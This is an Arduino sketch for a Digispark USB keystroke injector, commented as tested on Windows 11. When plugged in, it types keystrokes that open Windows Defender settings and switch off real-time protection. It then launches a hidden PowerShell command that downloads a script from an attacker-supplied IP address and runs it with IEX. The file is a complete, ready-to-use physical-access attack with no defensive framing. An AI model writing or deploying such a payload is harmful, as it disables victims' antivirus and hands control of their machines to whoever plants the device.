#include "DigiKeyboard.h"
#define KEY_ARROW_DOWN 0x51

//TESTTED ON WIN 11
//NOTHING FANCY!

void setup() {
  DigiKeyboard.sendKeyStroke(0);
  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
  DigiKeyboard.delay(100);
  DigiKeyboard.println("Windowsdefender://threat/"); //TURNING OFF WINDEF
  DigiKeyboard.delay(200);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(500);
  DigiKeyboard.sendKeyStroke(KEY_ARROW_DOWN);
  DigiKeyboard.delay(800);
  DigiKeyboard.sendKeyStroke(KEY_ARROW_DOWN);
  DigiKeyboard.delay(800);
  DigiKeyboard.sendKeyStroke(KEY_ARROW_DOWN);
  DigiKeyboard.delay(800);
  DigiKeyboard.sendKeyStroke(KEY_ARROW_DOWN);
  DigiKeyboard.delay(800);
  DigiKeyboard.sendKeyStroke(KEY_ARROW_DOWN);
  DigiKeyboard.delay(800);
  DigiKeyboard.sendKeyStroke(KEY_ARROW_DOWN);
  DigiKeyboard.delay(800);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(500);
  DigiKeyboard.sendKeyStroke(KEY_SPACE);
  DigiKeyboard.delay(500);
  DigiKeyboard.sendKeyStroke(KEY_ARROW_LEFT);
  DigiKeyboard.delay(200);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(200);
  DigiKeyboard.sendKeyStroke(KEY_F4, MOD_ALT_LEFT); // Exit after Turn off AV
  DigiKeyboard.delay(200);
  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
  DigiKeyboard.delay(500);
  DigiKeyboard.println(F("powershell.exe -windowstyle hidden -command IEX (New-Object Net.WebClient).DownloadString('http://[YOUR IP]:8000/r.ps1')"));
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  
}
  
void loop() {
  // nothing to do
}
